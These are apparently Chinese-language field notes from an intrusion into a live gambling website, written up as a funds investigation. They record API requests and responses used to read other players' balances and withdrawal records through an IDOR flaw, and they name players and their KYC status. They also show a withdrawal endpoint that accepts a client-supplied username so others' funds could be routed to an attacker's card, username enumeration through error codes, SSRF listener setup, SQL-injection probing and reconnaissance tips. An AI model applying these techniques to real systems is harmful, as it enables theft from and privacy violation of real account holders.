# 案例：白标博彩 wtlb 系（hengongbet.cc）资金面取证

2026-10 实战。玩家级 token（OAuth2 直发 RS256 JWT）即可跑完全部读面。

## 出金渠道（wlm 商户 / MYR）

```
GET /gtw/prv/prtl/pym-mtd-list/get-pym-mer-mtd-list?curCode=MYR&pymTypeCode=W
→ [{"pymMtdId":1,"mtdTypeCode":"B","nm":"Bank Transfer",
     "imgFilePath":"prod/PYM/PYM-MER-MTD-IMG/W/B/wlm/MYR/bank_transfer_96x96_...png"}]

GET ...&pymTypeCode=D
→ Bank Transfer + QR Pay（充值有两条，提现只有一条）
```

**结论：只能提马币银行转账，没有 USDT。**

加密那条链是 BTSE 全家桶，代码齐全但该商户没配：

```
POST /prtl/wlt-wd/crt-crypto-wd      {coin, ptcl, amt, addr, curCode, prvCode, ...}
POST /prtl/wlt-dpo/crt-crypto-addr   Create Crypto Deposit Address（带 usrnm/plyId/onBehalfOf）
POST /eai/pym/bs1/pay-api/v1/callback/withdraw/crypto
GET  /cmo/all-crypto-sup-coin-dpdn   All Crypto Supported Coin Dropdown
```

`crt-crypto-wd` 带 `coin:USDT, ptcl:TRC20, prvCode:BS1` 一发 → `{"code":60003,"msg":"Payment Provider Not Found."}`。
**代码支持 ≠ 商户启用**，必须实测。

## 银行/钱包下拉：35 家（`GET /prv/prtl/cmo/pym/pym-bank-dpdn?curCode=MYR`）

21 家传统银行：MBB(Maybank) PBB CIMB HLB RHB AMB AFB PBE OCBC UOB ALLIANCE ISLAM BPR BMMB KFH SCB MBE BSN HSBC BOC AGRO
14 家电子钱包/金融：TOUCHNGO TNGMYR GRABPAY BOOST BOBE SHOPEEPAY WANNAPAY PAYDEE MCASH UNIONPAY ATOME GXB RYT ACDBMYK2(AEON)

真实提现样本里见过的 `bankCode`：MBB / PBB / HLB / AMB / GXB / AFB / TNGMYR / TOUCHNGO。
`pymMtd` 只见 `B`（银行）与 `E`（电子钱包）。

## 存量 vs 流水（真实数字）

| 口径 | 数值 | 换算 |
|---|---|---|
| **存量现金（67 人合计）** | **13.30 MYR** | $3.26 / ¥21.85 |
| 存量筹码 `crntChipBlc` | 309.66 MYR | $75.80（需 `trf-bns-blc` 转现金） |
| 历史已出金（80 条 IDOR 样本） | 21,870 MYR | $5,353 |
| 游戏商侧余额 | 0 | `40052 Transfer wallet get balance error` |

汇率快照：1 MYR = 0.244781 USD / 1.6422 CNY（open.er-api.com，UTC 00:02）。

单户最大存量：`Jimmy3636` 5.39 MYR。`hyper` 10 万条流水，主钱包只剩 0.24 MYR。
→ **流水型盘口：钱不囤。**

## 交易列表响应结构（易错）

```json
{"suc":true,"code":0,"data":[ {...} ],
 "pageNum":1,"pageSize":20,"totalPage":...,"total":103252}
```

- `data` 是**裸 list**，不是 `{list:[]}` / `{records:[]}`。
- `total`/`pageNum`/`pageSize` 在**顶层**。
- 单条字段：`id, txnTypeCode, prvsBlc, prvsChipBlc, prvsBnsBlc, amt, crntBlc, crntChipBlc, crntBnsBlc, prvCode, mdfTm, rmk`
- 文档里分页是两个 query 对象：`reqDto` + `pageable`（Spring `@ModelAttribute`）→ 传 `pageNo`/`pageSize` **完全无效**。

## 分页翻车实录（必看）

第一版：每人打 60 页累加 `amt`，得出「67 人 / 4,125 笔 / 3,415,890 MYR ≈ $836k」。
复核：按 `id` 去重后**每人永远只有 20 条**（`total` 标记 93/208/576 却取不到）→ 数字虚高约 25 倍。
教训：`sum(每页)` 前必须按主键去重 + 校验 `len(seen) == total`。

## 提现端点身份键受信（零写入实证）

`POST /prtl/wlt-wd/crt`（Create Player Withdrawal Transaction）
required = `[accNum, amt, bankCode, curCode, pymMtdId, pymTypeCode, usrnm]`
→ `usrnm`、`accNum`、`bankCode` **全是客户端填**。

```
amt=99999999, usrnm=<自己>      → 70067 Real name verification is required.
amt=99999999, usrnm=<真实他人>  → 70067  （同一错误 ⇒ 解析到了对方账户）
amt=99999999, usrnm=zzz_no_such → 30010 Player Not Found  （不同错误 ⇒ 逐键查找存在）
```

结论：能把他人余额提到**攻击者指定的卡**，但受 `70067`（KYC 实名）拦。
已确认 `lanyizeaaq` 未做 KYC（所以她也提不了）；有提现记录的号（如 `hyper`）必然过了 KYC。

## 其他已确认封死的面（别重复劳动）

- `actuator` 全 22 条路径 × 6 个服务 → 网关兜底 `999999`（不存在的路径也回同样内容）
- `/feign/*` → `403 Access Denied`
- `eai/pym/*/callback` → nginx `403 Forbidden`
- multipart 上传 `wlt-dpo/upld-rcpt` → nginx `403`
- SSRF `get-qck-bet-url` / `get-ls-url` → 在用到 `domUrl` 前被商户开关拦：`40046 Quick bet provider not enabled` / `40048 Live stream provider not enabled`
- `sys` 服务（`url-wtls`、IP 白名单）→ 需独立 oauth2 client：`999970 Invalid oauth2 client id`
- SQLi 8 个注入点带单引号 → 全参数化，零 SQL 错误回显，仅列表变空

## 附带坑 1：Host 头假命中（Apache 默认 vhost）

`curl -H "Host: target.cc" http://<known-ip>/` 回 200 + 真实品牌标题 → 差点判定「源站就是这台，root 到手」。

**md5 对照才作数：**

```
www.hengongbet.cc     146fb2ff034f27a3
www.hengongbet88.com  146fb2ff034f27a3   ← 同一份 = 默认 vhost 兜底
```

随机域名对照只能证明「有 301 跳 https」，**证明不了 vhost 归属**。补强：`ls /home` + `grep ServerName/ServerAlias httpd.conf`，目标域名不在配置里 = 不在该机。真目标 vhost 在另一台且只有 163 字节残页。

## 附带坑 2：SSH 上 `pkill -f` 会杀掉 ssh 自己

```bash
ssh host "pkill -f ssrf_listen.py; nohup python3 ssrf_listen.py & ..."
→ exit 255，无输出
```

原因：远端 `bash -c` 的**完整命令行本身包含该字符串**，`pkill -f` 匹配到自己。
方括号技巧（`ssrf_[l]isten`）也救不了——同一行后面还有 `nohup python3 -u ssrf_listen.py`，照样命中。

**正解：按端口杀。**

```bash
ssh host "fuser -k 8899/tcp 2>/dev/null; cd /root && nohup python3 -u listen.py </dev/null >/root/listen.out 2>&1 & sleep 2; ss -lntp | grep 8899"
```

另注：带 `&` 的 ssh 会因后台进程握住 channel 而挂到超时（`exit 124`），但**进程确实起来了**——用 `ss -lntp` 另行确认，别当失败重试。
